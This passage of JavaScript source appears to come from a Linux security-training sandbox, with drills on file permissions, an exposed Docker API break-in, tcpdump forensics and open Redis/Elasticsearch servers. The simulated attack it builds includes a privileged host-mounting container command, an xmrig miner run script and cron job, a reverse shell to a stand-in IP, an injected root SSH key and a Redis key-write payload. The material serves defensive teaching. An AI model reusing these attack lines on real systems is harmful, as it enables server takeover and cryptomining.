        ["ssh deploy@bank-app", "sudo chown bank:bank /srv/bank/.env", "sudo chmod 600 /srv/bank/.env", "sudo ls -la /srv/bank", "exit"],
        w => { const n = FS.get(host(w, "bank-app") || { fs: {} }, "/srv/bank/.env"); return !!n && n.o === "bank" && (n.m & 0o077) === 0; }, "s0-perms-procs"),
      D("s3-key", "Permissions", "Your private SSH key `~/.ssh/id_ed25519` can be read by every user on the server. Fix it",
        "A private key must be readable by you alone. SSH itself refuses to use keys that others can read.",
        "`chmod 600 ~/.ssh/id_ed25519`",
        ["ssh deploy@bank-app", "chmod 600 ~/.ssh/id_ed25519", "ls -l ~/.ssh", "exit"],
        w => { const n = FS.get(host(w, "bank-app") || { fs: {} }, "/home/deploy/.ssh/id_ed25519"); return !!n && (n.m & 0o077) === 0; }, "s1-keys"),
      D("s3-ww", "Permissions", "Find files that ANY user can change (world-writable) under /opt and /srv",
        "find can search by permission. \"o+w\" means \"others can write\". Limit it to files (-type f).",
        "`find /opt /srv -type f -perm -o+w`",
        ["ssh deploy@bank-app", "find /opt -type f -perm -o+w", "exit"], (w, H) => out(H, /find\b.*-perm/, /nightly-report\.sh/, "bank-app"), "s0-perms-procs"),
      D("s3-script", "Permissions", "root runs `/opt/scripts/nightly-report.sh` every night, and anyone can edit it, so anyone could make root do anything. Fix it",
        "A script that root runs must be owned by root and writable only by root. 755 means: owner can change it, everyone else can only read and run it.",
        "`sudo chown root:root /opt/scripts/nightly-report.sh`, then `sudo chmod 755 /opt/scripts/nightly-report.sh`",
        ["ssh deploy@bank-app", "sudo chown root:root /opt/scripts/nightly-report.sh", "sudo chmod 755 /opt/scripts/nightly-report.sh", "ls -l /opt/scripts", "exit"],
        w => { const n = FS.get(host(w, "bank-app") || { fs: {} }, "/opt/scripts/nightly-report.sh"); return !!n && n.o === "root" && (n.m & 0o022) === 0; }, "s0-perms-procs"),
      D("s3-suid", "Permissions", "Some programs always run as root, whoever starts them (the SUID bit). Find them all, and spot the one that isn't a normal system program",
        "SUID shows as an \"s\" in the permissions and as 4000 in numbers. find can search for it. passwd, sudo, su and mount need it; anything else is suspicious.",
        "`find / -type f -perm -4000`",
        ["ssh deploy@bank-app", "sudo find / -type f -perm -4000", "exit"], (w, H) => out(H, /find\b.*-perm\s+[-/]?(4000|u\+s)/, /backup-helper/, "bank-app"), "s0-perms-procs"),
      D("s3-unsuid", "Permissions", "Remove the SUID bit from `/usr/local/bin/backup-helper`",
        "chmod can remove one permission without touching the others: \"u-s\" means \"take the s away from the owner\".",
        "`sudo chmod u-s /usr/local/bin/backup-helper`",
        ["ssh deploy@bank-app", "sudo chmod u-s /usr/local/bin/backup-helper", "ls -l /usr/local/bin/backup-helper", "exit"],
        w => { const n = FS.get(host(w, "bank-app") || { fs: {} }, "/usr/local/bin/backup-helper"); return !!n && !(n.m & 0o4000); }, "s0-perms-procs"),
      D("s3-history", "Secrets", "Someone typed the database password straight into a command. Find it in deploy's shell history",
        "Bash saves every command you type in ~/.bash_history. Search it for words like pass, postgres or a colon followed by @.",
        "`grep -n postgres ~/.bash_history`",
        ["ssh deploy@bank-app", "grep -n postgres ~/.bash_history", "exit"], (w, H) => out(H, /history/, /Purr-Vault/, "bank-app"), "s11-leak"),
      D("s3-scrub", "Secrets", "Delete that line from the history file. (In real life, also change the password: once written down, treat it as leaked.)",
        "sed -i can delete every line that matches a pattern, in place.",
        "`sed -i '/Purr-Vault/d' ~/.bash_history`",
        ["ssh deploy@bank-app", "sed -i '/Purr-Vault/d' ~/.bash_history", "grep -c Purr ~/.bash_history", "exit"],
        w => { const t = FS.read(host(w, "bank-app") || { fs: {} }, "/home/deploy/.bash_history"); return t != null && !/Purr-Vault/.test(t); }, "s11-leak"),
      D("s3-root", "Least privilege", "The bank app runs as root, so a bug in it could take over the whole server. Make it run as the `bank` account instead",
        "The account a service runs as is the User= line in its unit file. Change it, tell systemd to re-read its files, restart the service, then check which user the process runs as.",
        "`sudo sed -i 's/^User=root/User=bank/' /etc/systemd/system/bank.service`, `sudo systemctl daemon-reload`, `sudo systemctl restart bank`, `ps aux | grep server.js`",
        ["ssh deploy@bank-app", "sudo sed -i 's/^User=root/User=bank/' /etc/systemd/system/bank.service", "sudo systemctl daemon-reload", "sudo systemctl restart bank", "ps aux | grep server.js", "exit"],
        w => { const h = host(w, "bank-app"); return !!h && unitOn(h, "bank") && /^User=bank$/m.test(FS.read(h, "/etc/systemd/system/bank.service") || "") && h.procs.some(p => p.unit === "bank" && p.user === "bank"); }, "s1-systemd"),
      D("s3-alex", "Accounts", "Alex left the company last month, but their account still exists, with admin rights and an SSH key. Remove Alex's access completely",
        "Check who has admin rights (the sudo group). Then delete the account and its home folder, which also removes the SSH key inside it.",
        "`getent group sudo`, then `sudo deluser --remove-home alex`",
        ["ssh deploy@bank-app", "getent group sudo", "sudo deluser --remove-home alex", "getent group sudo", "exit"],
        w => { const h = host(w, "bank-app"); return !!h && !h.users.alex && !anyFile(h, "authorized_keys", /alex@old-laptop/); }, "s1-harden")
    ] });

  /* ================= sec4: the port nobody closed (an exposed Docker API) ================= */
  const C2 = "198.51.100.66";
  EX({ id: "sec4", stage: 11, sec: true, tag: "S4", icon: "🛡", title: "Security: the port nobody closed", base: [],
    story: `Your weekly network scan shows something new on \`pay-api\`, the server that handles Paw Bank's payments. Months ago someone opened Docker's control port to the network "just for a quick test" and forgot. **Docker's API has no password**: anyone who can reach it can start containers, and a container started with \`--privileged -v /:/host\` can do anything to the server. An attacker found it. Follow the trail from the network to the server: scan, ask the port, read the logs, look at live connections, then throw them out and close the door for good. Log in with \`ssh deploy@pay-api\` (you have sudo).\n\n**Network words you'll meet:** a *port* is a numbered door on a machine; *listening* means a program waits at that door; an *established* connection is a conversation that's already open; a *reverse shell* is the attacker's trick of making YOUR server call THEM, because outgoing connections are rarely blocked.`,
    why: "Exposed Docker APIs (port 2375) are one of the most common ways servers get taken over: automated bots scan the whole internet for them every day and install crypto-miners within minutes.",
    note: "Sandbox ready. Start like your weekly scan does: `nmap -p- pay-api`.",
    extra(w) {
      Sim.ensure.home(w);
      const h = server(w, "pay-api", { ip: "203.0.113.80", priv: "10.30.4.10", vnet: "pawbank", label: "pay-api (payments)" });
      listen(w, h, "nginx: master process /usr/sbin/nginx -g daemon on;", [80, 443]);
      Sim.ensure.pkg(w, h, "docker");
      FS.write(h, "/etc/systemd/system/docker.service.d/override.conf", "# quick test for the CI runner (March) - TODO remove\n[Service]\nExecStart=\nExecStart=/usr/bin/dockerd -H fd:// -H tcp://0.0.0.0:2375\n");
      Sim.systemd.stop(w, h, "docker"); Sim.systemd.start(w, h, "docker");
      // what the attacker did through the open API
      const x = Sim.ctx(w, { host: "pay-api", user: "root", cwd: "/root", env: { HOME: "/root" } });
      try { Sim.runList(x, Sim.parseLine("docker run -d --name kube-sys --privileged -v /:/host --restart always alpine:3.20 sleep infinity")); } catch (e) { /* the drill still works without the container */ }
      for (const [m, path] of [["GET", "/_ping"], ["GET", "/v1.47/info"], ["GET", "/v1.47/containers/json"], ["POST", "/v1.47/images/create?fromImage=alpine&tag=3.20"], ["POST", "/v1.47/containers/create?name=kube-sys"], ["POST", "/v1.47/containers/kube-sys/start"], ["POST", "/v1.47/containers/kube-sys/exec"]]) Sim.jlog(w, h, "docker", `level=info msg="API request" method=${m} path="${path}" remote="${C2}:51022"`);
      FS.mkdir(h, "/root/.ssh", { m: 0o700 }); FS.append(h, "/root/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJx7nR4dockerApiAbuseKey0q9 ops@build-runner\n", { m: 0o600 });
      FS.mkdir(h, "/var/tmp/.kube", { m: 0o755 });
      Sim.writeElf(h, "/var/tmp/.kube/xmrig", "miner");
      FS.write(h, "/var/tmp/.kube/run.sh", "#!/bin/sh\npgrep -f xmrig >/dev/null || /var/tmp/.kube/xmrig -o stratum+tcp://203.0.113.250:3333\n", { m: 0o755 });
      FS.write(h, "/etc/cron.d/kube-sys", "# kube-sys health\n* * * * * root /var/tmp/.kube/run.sh >/dev/null 2>&1\n");
      Sim.elf.miner({ w, h, user: "root" }, ["-o", "stratum+tcp://203.0.113.250:3333"], "/var/tmp/.kube/xmrig");
      Sim.spawn(w, h, { user: "root", cmd: "bash -i", conns: [{ to: C2, port: 4444 }], sec: "revshell", mem: 0.2 });
    },
    drills: [
      D("s4-scan", "Scanning", "Run the weekly scan: check every port on pay-api from your laptop and find the one that shouldn't be open",
        "A web server should only answer on SSH, HTTP and HTTPS. Scan all ports, with versions, and look for anything else.",
        "`nmap -p- -sV pay-api`",
        ["nmap -p- -sV pay-api"], (w, H) => out(H, /^nmap\b/, /2375\/tcp\s+open/, "laptop"), "s2-listening"),
      D("s4-ask", "Network", "Is it really open to anyone? Ask that port for its version from your laptop, with no login at all",
        "Docker's API speaks plain HTTP. If it answers a stranger, anyone on the internet can control Docker on that server.",
        "`curl -s http://pay-api:2375/version`",
        ["curl -s http://pay-api:2375/version"], (w, H) => out(H, /curl\b.*2375/, /ApiVersion/), "s2-listening"),
      D("s4-theirs", "Network", "See what the attacker saw: list the running containers through the open port. One isn't yours",
        "The same API lists containers at /containers/json. Look for one that mounts the whole server (/) and runs privileged.",
        "`curl -s http://pay-api:2375/containers/json`",
        ["curl -s http://pay-api:2375/containers/json"], (w, H) => out(H, /curl\b.*2375.*containers/, /kube-sys/), "s3-box"),
      D("s4-why", "Investigation", "On pay-api, find the setting that opened the port to the network",
        "Services can be changed by \"drop-in\" files in /etc/systemd/system/NAME.service.d/. systemctl cat shows the unit file and all its drop-ins together.",
        "`systemctl cat docker` (or `ls /etc/systemd/system/docker.service.d/`)",
        ["ssh deploy@pay-api", "systemctl cat docker", "exit"], (w, H) => out(H, /systemctl\s+cat\b|override\.conf|docker\.service\.d/, /tcp:\/\/0\.0\.0\.0:2375/, "pay-api"), "s1-systemd"),
      D("s4-logs", "Reading logs", "Read Docker's log on pay-api and find the IP address that used the API",
        "Every API call is logged with the caller's address (remote=). The journal keeps logs per service.",
        "`sudo journalctl -u docker | grep remote`",
        ["ssh deploy@pay-api", "sudo journalctl -u docker | grep remote", "exit"], (w, H) => out(H, /journalctl\b.*docker/, /198\.51\.100\.66/, "pay-api"), "s1-logs"),
      D("s4-conns", "Network", "Find the attacker's live connections: which programs on pay-api are talking to the outside right now?",
        "Listening ports are doors waiting for visitors. Established connections are conversations already going on. ss without -l shows those, and -p adds the program.",
        "`sudo ss -tnp`",
        ["ssh deploy@pay-api", "sudo ss -tnp", "exit"], (w, H) => out(H, /\b(ss|netstat|lsof)\b/, /198\.51\.100\.66:4444/, "pay-api"), "s2-listening"),
      D("s4-inspect", "Containers", "Look closely at the attacker's container: prove it is privileged and has the whole server mounted",
        "docker inspect shows how a container was started. Privileged plus a bind mount of / means full control of the host.",
        "`sudo docker inspect kube-sys | grep -A3 -E \"Privileged|Binds\"`",
        ["ssh deploy@pay-api", "sudo docker inspect kube-sys", "exit"], (w, H) => out(H, /docker\s+inspect\b/, /"Privileged": true/, "pay-api"), "s3-box"),
      D("s4-stop", "Clean up", "Stop the attack now: delete their scheduled job, kill the reverse shell and the miner, and remove their container",
        "Delete the cron job first or the miner comes back within a minute. pkill can match the full command line with -f. docker rm -f stops and deletes a container.",
        "`sudo rm /etc/cron.d/kube-sys`, `sudo pkill -f 'bash -i'`, `sudo pkill -f xmrig`, `sudo docker rm -f kube-sys`",
        ["ssh deploy@pay-api", "sudo rm /etc/cron.d/kube-sys", "sudo pkill -f 'bash -i'", "sudo pkill -f xmrig", "sudo docker rm -f kube-sys", "sudo rm -rf /var/tmp/.kube", "sudo ss -tnp", "exit"],
        w => { const h = host(w, "pay-api"); return !!h && !h.procs.some(p => p.sec) && !(h.docker && Object.values(h.docker.ctrs).some(c => c.cname === "kube-sys")) && !FS.get(h, "/etc/cron.d/kube-sys"); }, "s3-box"),
      D("s4-key", "Accounts", "Through the container they could write anywhere, and they added an SSH key for root. Find it and remove it",
        "Look at root's authorized_keys. Keys you don't recognise go. Delete the line by its comment.",
        "`sudo cat /root/.ssh/authorized_keys`, then `sudo sed -i '/build-runner/d' /root/.ssh/authorized_keys`",
        ["ssh deploy@pay-api", "sudo cat /root/.ssh/authorized_keys", "sudo sed -i '/build-runner/d' /root/.ssh/authorized_keys", "exit"],
        w => !anyFile(host(w, "pay-api"), "authorized_keys", /build-runner/), "s1-keys"),
      D("s4-close", "Services", "Close the door for good: remove the drop-in file, make systemd re-read its files and restart Docker, then check port 2375 is gone",
        "Docker should only listen on its local socket. If you ever need to control Docker remotely, use SSH (docker -H ssh://user@host), never plain TCP.",
        "`sudo rm /etc/systemd/system/docker.service.d/override.conf`, `sudo systemctl daemon-reload`, `sudo systemctl restart docker`, `sudo ss -tlnp`",
        ["ssh deploy@pay-api", "sudo rm /etc/systemd/system/docker.service.d/override.conf", "sudo systemctl daemon-reload", "sudo systemctl restart docker", "sudo ss -tlnp", "exit"],
        w => { const h = host(w, "pay-api"); return !!h && !Sim.dockerTcp(h) && !Net.listeners(w, h).some(l => l.port === 2375); }, "s1-systemd"),
      D("s4-fw", "Firewall", "Defence in depth: turn on pay-api's firewall so the internet only reaches SSH and HTTPS, and block all traffic going OUT to the attacker's address",
        "Inbound rules stop strangers knocking. An outbound rule stops a hacked program from calling home. Both together mean one mistake isn't enough to get in.",
        "`sudo ufw allow OpenSSH`, `sudo ufw allow 443/tcp`, `sudo ufw deny out to 198.51.100.66`, `sudo ufw enable`",
        ["ssh deploy@pay-api", "sudo ufw allow OpenSSH", "sudo ufw allow 443/tcp", "sudo ufw deny out to 198.51.100.66", "sudo ufw enable", "y", "sudo ufw status", "exit"],
        w => { const h = host(w, "pay-api"); return !!h && h.ufw.on && Sim.fw.allows(h, 22, ME) && Sim.fw.allows(h, 443, ME) && !Sim.fw.allows(h, 2375, ME) && Sim.fw.blocksOut(h, C2, 4444); }, "s2-subnets"),
      D("s4-prove", "Scanning", "Prove it from the outside: scan port 2375 on pay-api again. It must no longer be open",
        "Always check a fix the way an attacker would see it.",
        "`nmap -p 2375,22,443 pay-api` (after closing the port)",
        ["ssh deploy@pay-api", "sudo rm /etc/systemd/system/docker.service.d/override.conf", "sudo systemctl daemon-reload", "sudo systemctl restart docker", "exit", "nmap -p 2375,22,443 pay-api"],
        (w, H) => out(H, /^nmap\b.*pay-api/, /2375\/tcp\s+(closed|filtered)/, "laptop"), "s2-listening")
    ] });

  /* ================= sec5: network forensics with tcpdump ================= */
  const LAN = { gw: "10.30.3.1", web: "10.30.3.10", ops: "10.30.3.15", panel: "10.30.3.20", files: "10.30.3.30", hr: "10.30.3.42" };
  const BEACON = "203.0.113.200";
  const capture = () => {
    const P = [], r = rng(99); let sec = 9 * 3600 + 14 * 60;
    const tt = () => { sec += 0.2 + r() * 1.4; const s2 = Math.floor(sec), us = Math.floor((sec - s2) * 1e6); return `${two(Math.floor(s2 / 3600))}:${two(Math.floor(s2 / 60) % 60)}:${two(s2 % 60)}.${String(us).padStart(6, "0")}`; };
    const eph = () => 40000 + Math.floor(r() * 20000);
    const dns = (src, name) => { const id = 1000 + Math.floor(r() * 60000), sp = eph(); P.push({ t: tt(), proto: "udp", src, sport: sp, dst: LAN.gw, dport: 53, info: `${id}+ A? ${name}.`, len: 30 + name.length }); P.push({ t: tt(), proto: "udp", src: LAN.gw, sport: 53, dst: src, dport: sp, info: `${id} 1/0/0 A 203.0.113.${50 + Math.floor(r() * 9)}`, len: 46 + name.length }); };
    const tls = (src, dst) => P.push({ t: tt(), proto: "tcp", src, sport: eph(), dst, dport: 443, flags: "P.", len: 300 + Math.floor(r() * 1200) });
    const b32 = n => { const a = "abcdefghijklmnopqrstuvwxyz234567"; let o = ""; for (let i = 0; i < n; i++) o += a[Math.floor(r() * 32)]; return o; };
    for (let round = 0; round < 6; round++) {
      dns(LAN.ops, "intranet.pawbank.example"); tls(LAN.ops, "203.0.113.50"); tls(LAN.ops, "203.0.113.50");
      dns(LAN.hr, `${b32(52)}.${b32(40)}.x9-sync.example`);
      P.push({ t: tt(), proto: "tcp", src: LAN.hr, sport: eph(), dst: BEACON, dport: 8443, flags: "P.", len: 212, info: "" });
      P.push({ t: tt(), proto: "tcp", src: BEACON, sport: 8443, dst: LAN.hr, dport: eph(), flags: "P.", len: 64 });
      if (round === 1) {
        // the infected laptop scans the office network
        for (const port of [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 3306, 3389, 5432, 8080]) { const sp = eph(); P.push({ t: tt(), proto: "tcp", src: LAN.hr, sport: sp, dst: LAN.web, dport: port, flags: "S", len: 0, seq: 1000 + port }); P.push({ t: tt(), proto: "tcp", src: LAN.web, sport: port, dst: LAN.hr, dport: sp, flags: [22, 80].includes(port) ? "S." : "R.", len: 0 }); }
      }
      if (round === 2) {
        const sp = eph();
        P.push({ t: tt(), proto: "tcp", src: LAN.ops, sport: sp, dst: LAN.files, dport: 21, flags: "P.", len: 13, info: "FTP: USER backup", data: "USER backup" });
        P.push({ t: tt(), proto: "tcp", src: LAN.files, sport: 21, dst: LAN.ops, dport: sp, flags: "P.", len: 34, info: "FTP: 331 Please specify the password.", data: "331 Please specify the password." });
        P.push({ t: tt(), proto: "tcp", src: LAN.ops, sport: sp, dst: LAN.files, dport: 21, flags: "P.", len: 21, info: "FTP: PASS Hunter2-backup", data: "PASS Hunter2-backup" });
        P.push({ t: tt(), proto: "tcp", src: LAN.files, sport: 21, dst: LAN.ops, dport: sp, flags: "P.", len: 23, info: "FTP: 230 Login successful.", data: "230 Login successful." });
      }
      if (round === 3) {
        const sp = eph(), body = "user=ops&password=Tabby-2026&remember=1";
        P.push({ t: tt(), proto: "tcp", src: LAN.ops, sport: sp, dst: LAN.panel, dport: 8080, flags: "P.", len: 182 + body.length, info: "HTTP: POST /login HTTP/1.1", data: `POST /login HTTP/1.1\nHost: 10.30.3.20:8080\nContent-Type: application/x-www-form-urlencoded\nContent-Length: ${body.length}\n\n${body}` });
        P.push({ t: tt(), proto: "tcp", src: LAN.panel, sport: 8080, dst: LAN.ops, dport: sp, flags: "P.", len: 96, info: "HTTP: HTTP/1.1 302 Found", data: "HTTP/1.1 302 Found\nLocation: /dashboard\nSet-Cookie: session=4f1c2a9e" });
      }
      P.push({ t: tt(), proto: "icmp", src: LAN.ops, dst: LAN.gw, info: "echo request, id 7, seq " + round, len: 64 });
      P.push({ t: tt(), proto: "icmp", src: LAN.gw, dst: LAN.ops, info: "echo reply, id 7, seq " + round, len: 64 });
    }
    return P;
  };
  // what "sudo tcpdump -i eth0" sees on the gateway right now: the same kinds of traffic, minus whatever the firewall drops
  Sim.liveTraffic = (w, h) => {
    if (!h.liveCap) return [];
    // a machine that is denied on every port can't send anything, so nothing comes back to it either
    const cutOff = ip => { const r = h.ufw.on && h.ufw.rules.find(q => q.from !== "any" && Net.inCidr(ip, q.from)); return !!r && r.ports.includes("any") && r.action !== "allow"; };
    return h.liveCap.filter(p => !cutOff(p.src) && !cutOff(p.dst) && Sim.fw.allows(h, p.dport || 0, p.src) && !Sim.fw.blocksOut(h, p.dst, p.dport));
  };
  EX({ id: "sec5", stage: 11, sec: true, tag: "S5", icon: "🛡", title: "Security: network forensics with tcpdump", base: [],
    story: `Something on Paw Bank's office network is misbehaving. The office gateway \`bank-gw\` (every office computer reaches the internet through it) recorded ten minutes of traffic to \`~/captures/office.pcap\`. Read it with **tcpdump** to find out which machine is infected, what it does, and which passwords travel the network unencrypted. Then cut the infected machine off at the gateway and prove it with a live capture. Log in with \`ssh deploy@bank-gw\`.\n\n**How to read a tcpdump line:** \`09:14:02.113201 IP 10.30.3.15.51234 > 10.30.3.1.53: ...\` means: at that time, *10.30.3.15* sent a packet from its port *51234* to *10.30.3.1* port *53* (53 is DNS). For TCP, \`Flags [S]\` is \"can we talk?\" (SYN), \`[S.]\` is \"yes\" (SYN-ACK: the port is open), \`[R.]\` is \"no\" (reset: closed) and \`[P.]\` carries data.\n\nThe office: \`10.30.3.1\` gateway and DNS, \`.10\` web server, \`.15\` ops PC, \`.20\` admin panel, \`.30\` file server, \`.42\` HR laptop.`,
    why: "Logs tell you what a program decided to write down. Packets tell you what really happened on the wire. Reading a capture is how you confirm an infection, find leaked passwords and prove a fix.",
    note: "Sandbox ready. `ssh deploy@bank-gw`, then `tcpdump -nn -r ~/captures/office.pcap -c 15`.",
    extra(w) {
      Sim.ensure.home(w);
      const h = server(w, "bank-gw", { ip: "203.0.113.90", priv: LAN.gw, vnet: "pawbank-office", label: "bank-gw (office gateway)" });
      const cap = capture();
      FS.mkdir(h, "/home/deploy/captures", { o: "deploy", g: "deploy", m: 0o750 });
      FS.write(h, "/home/deploy/captures/office.pcap", "ÔÃ²¡\u0002\u0000\u0004\u0000 (pcap capture data)\n", { o: "deploy", g: "deploy", m: 0o640 });
      h.fs["/home/deploy/captures/office.pcap"].pcap = cap; h.fs["/home/deploy/captures/office.pcap"].sz = cap.length * 96;
      h.liveCap = cap.filter(p => p.src === LAN.hr || p.dst === LAN.hr || p.src === LAN.ops).slice(0, 40);
      h.ufw = { on: true, in: "deny", rules: [{ action: "allow", ports: ["22"], label: "OpenSSH", from: "any" }, { action: "allow", ports: ["any"], label: "Anywhere", from: "10.30.3.0/24" }] };
    },
    drills: [
      D("s5-read", "Packets", "Open the capture and read the first 15 packets",
        "tcpdump can read a saved capture with -r. -nn shows numbers instead of names (faster, and no confusing guesses). -c limits how many packets it prints.",
        "`tcpdump -nn -r ~/captures/office.pcap -c 15`",
        ["ssh deploy@bank-gw", "tcpdump -nn -r ~/captures/office.pcap -c 15", "exit"], (w, H) => out(H, /tcpdump\b.*-r/, /IP \d+\.\d+\.\d+\.\d+/, "bank-gw"), "s2-listening"),
      D("s5-talkers", "Packets", "Which machines send the most packets? Count packets per sending IP address",
        "In each line, the third word is the sender (IP.port). Cut off the port, then count. The same pipe you used for logs works here.",
        "`tcpdump -nn -r ~/captures/office.pcap | awk '{print $3}' | cut -d. -f1-4 | sort | uniq -c | sort -rn`",
        ["ssh deploy@bank-gw", "tcpdump -nn -r ~/captures/office.pcap | awk '{print $3}' | cut -d. -f1-4 | sort | uniq -c | sort -rn", "exit"], (w, H) => out(H, /tcpdump\b.*\|.*uniq\s+-c/, /\d+\s+10\.30\.3\.42/, "bank-gw"), "s0-text"),
      D("s5-scan", "Port scans", "One machine knocked on many different ports of the web server: a port scan. Find which machine it was",
        "A scan is lots of \"can we talk?\" packets (Flags [S]) to different ports, very fast. Show only packets to the web server and look at who sends [S].",
        "`tcpdump -nn -r ~/captures/office.pcap dst host 10.30.3.10 | grep 'Flags \\[S\\]'`",
        ["ssh deploy@bank-gw", "tcpdump -nn -r ~/captures/office.pcap dst host 10.30.3.10 | grep 'Flags \\[S\\]'", "exit"], (w, H) => out(H, /tcpdump\b.*10\.30\.3\.10|tcpdump\b.*\|\s*grep\b.*S/, /10\.30\.3\.42\.\d+ > 10\.30\.3\.10\.\d+: Flags \[S\]/, "bank-gw"), "s2-listening"),
      D("s5-open", "Port scans", "Which ports on the web server answered \"yes\" to the scan (they are open)?",
        "An open port answers a SYN with a SYN-ACK: Flags [S.]. Closed ports answer with a reset, [R.]. Show packets FROM the web server.",
        "`tcpdump -nn -r ~/captures/office.pcap src host 10.30.3.10 | grep 'S\\.'`",
        ["ssh deploy@bank-gw", "tcpdump -nn -r ~/captures/office.pcap src host 10.30.3.10", "exit"], (w, H) => out(H, /tcpdump\b.*10\.30\.3\.10/, /10\.30\.3\.10\.(22|80) > [\d.]+: Flags \[S\.\]/, "bank-gw"), "s2-listening"),
      D("s5-ftp", "Cleartext", "Someone logged in to the file server with FTP. FTP sends passwords as plain text. Find the password in the capture",
        "-A prints what's inside each packet as text. FTP uses port 21 and sends the password in a line starting with PASS.",
        "`tcpdump -nn -A -r ~/captures/office.pcap port 21`",
        ["ssh deploy@bank-gw", "tcpdump -nn -A -r ~/captures/office.pcap port 21", "exit"], (w, H) => out(H, /tcpdump\b.*port\s+21/, /PASS \S+/, "bank-gw"), "s2-https"),
      D("s5-http", "Cleartext", "The admin panel on 10.30.3.20 uses plain HTTP, not HTTPS. Find the username and password someone typed into its login form",
        "Without HTTPS, a login form travels as readable text. The panel listens on port 8080. Print packet contents.",
        "`tcpdump -nn -A -r ~/captures/office.pcap port 8080`",
        ["ssh deploy@bank-gw", "tcpdump -nn -A -r ~/captures/office.pcap port 8080", "exit"], (w, H) => out(H, /tcpdump\b.*port\s+8080/, /password=/, "bank-gw"), "s2-https"),
      D("s5-dns", "DNS", "Data is leaking out hidden inside DNS lookups. Find the machine asking for very long, random-looking names, and the domain they end in",
        "Normal DNS questions are short names like intranet.pawbank.example. Stolen data can be smuggled out by putting it in the name itself. DNS is UDP port 53.",
        "`tcpdump -nn -r ~/captures/office.pcap udp port 53`",
        ["ssh deploy@bank-gw", "tcpdump -nn -r ~/captures/office.pcap udp port 53", "exit"], (w, H) => out(H, /tcpdump\b.*(port\s+53|udp)/, /10\.30\.3\.42\.\d+ > 10\.30\.3\.1\.53: \d+\+ A\? \w{30,}/, "bank-gw"), "s2-dns"),
      D("s5-beacon", "Beaconing", "The infected laptop also calls one server on the internet again and again (\"beaconing\" to its controller). Find that server's address and port",
        "Show only TCP from the HR laptop that does NOT go to the office network. The same outside address keeps coming back.",
        "`tcpdump -nn -r ~/captures/office.pcap 'src host 10.30.3.42 and tcp and not dst net 10.30.3.0/24'`",
        ["ssh deploy@bank-gw", "tcpdump -nn -r ~/captures/office.pcap 'src host 10.30.3.42 and tcp and not dst net 10.30.3.0/24'", "exit"], (w, H) => out(H, /tcpdump\b.*10\.30\.3\.42/, /203\.0\.113\.200\.8443/, "bank-gw"), "s2-listening"),
      D("s5-cut", "Firewall", "Cut the infected laptop off at the gateway: block everything from 10.30.3.42, and block all traffic going out to the controller 203.0.113.200",
        "The gateway's rules allow the whole office (10.30.3.0/24). First match wins, so the block for the laptop must go ABOVE that rule. Add an outbound block too, in case the laptop's address changes.",
        "`sudo ufw status numbered`, `sudo ufw insert 1 deny from 10.30.3.42`, `sudo ufw deny out to 203.0.113.200`",
        ["ssh deploy@bank-gw", "sudo ufw status numbered", "sudo ufw insert 1 deny from 10.30.3.42", "sudo ufw deny out to 203.0.113.200", "sudo ufw status numbered", "exit"],
        w => { const h = host(w, "bank-gw"); return !!h && h.ufw.on && !Sim.fw.allows(h, 53, LAN.hr) && Sim.fw.allows(h, 53, LAN.ops) && Sim.fw.blocksOut(h, BEACON, 8443); }, "s2-subnets"),
      D("s5-live", "Packets", "Prove it with a live capture on the gateway: watch traffic from the HR laptop. Nothing should get through any more",
        "Capturing live needs root. -i picks the network card (eth0). The summary line at the end says how many packets matched.",
        "`sudo tcpdump -i eth0 -nn -c 20 host 10.30.3.42` (after blocking it)",
        ["ssh deploy@bank-gw", "sudo ufw insert 1 deny from 10.30.3.42", "sudo ufw deny out to 203.0.113.200", "sudo tcpdump -i eth0 -nn -c 20 host 10.30.3.42", "exit"],
        (w, H) => { const h = host(w, "bank-gw"); return !!h && !Sim.fw.allows(h, 53, LAN.hr) && out(H, /tcpdump\b.*-i\b.*10\.30\.3\.42/, /^0 packets captured/m, "bank-gw"); }, "s2-subnets")
    ] });

  /* ================= sec6: open databases (Redis and Elasticsearch on the internet) ================= */
  const svcUnit = (w, h, name, exec, user, desc) => {
    const t = `[Unit]\nDescription=${desc}\nAfter=network.target\n\n[Service]\nUser=${user}\nExecStart=${exec}\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n`;
    FS.write(h, `/etc/systemd/system/${name}.service`, t);
    const u = Sim.systemd.unit(h, name); u.loaded = Sim.hash(t); u.loadedText = t; u.enabled = true; Sim.systemd.start(w, h, name);
  };
  const strongPass = p => !!p && p.length >= 16 && !/^(redis|password|foobared|changeme)/i.test(p);
  EX({ id: "sec6", stage: 11, sec: true, tag: "S6", icon: "🛡", title: "Security: databases open to the internet", base: [],
    story: `\`ledger-cache\` runs Redis (a fast in-memory store) and Elasticsearch (a search database) for Paw Bank. Both were installed with settings that listen on **every** network address and ask for **no password**. Internet-wide studies keep finding the same thing: databases like these are among the most-scanned ports on the internet, and most of the ones left open get attacked. Bots found this one too: one wrote its own SSH key onto the server through Redis, another wiped the search data and left a ransom note. Investigate from your laptop first (like the attacker did), then fix it on the server with \`ssh deploy@ledger-cache\`.\n\n**The rule to remember:** a database should listen on \`127.0.0.1\` (only the same machine) or on a private address, and always have a password. Never \`0.0.0.0\` with no password.`,
    why: "Redis on port 6379 and Elasticsearch on 9200 with no password are found by bots within hours. The Redis trick (make it save its data as /root/.ssh/authorized_keys) turns an open cache into a full server takeover.",
    note: "Sandbox ready. Start from your laptop: `nmap -sV ledger-cache`.",
    extra(w) {
      Sim.ensure.home(w);
      w.hosts.laptop.pkgs["redis-tools"] = true; // redis-cli on your laptop
      const h = server(w, "ledger-cache", { ip: "203.0.113.85", priv: "10.30.5.10", vnet: "pawbank", label: "ledger-cache (Redis + search)" });
      Sim.addUser(w, h, "redis", { shell: "/usr/sbin/nologin", noHome: true }); Sim.addUser(w, h, "elasticsearch", { shell: "/usr/sbin/nologin", noHome: true });
      h.pkgs["redis-server"] = true; h.pkgs["redis-tools"] = true;
      FS.write(h, "/etc/redis/redis.conf", "# Redis configuration (installed by the old setup script)\nbind 0.0.0.0\nport 6379\nprotected-mode no\n# requirepass foobared\ndir /var/lib/redis\ndbfilename dump.rdb\n", { o: "redis", g: "redis", m: 0o640 });
      h.redisData = { "session:8f2a19": "{\"user\":\"ops\",\"exp\":1765000000}", "rate:login:198.51.100.40": "3", crackit: "\n\n\nssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC7sim0crackitRedisKey9xQ attacker@crackit\n\n\n" };
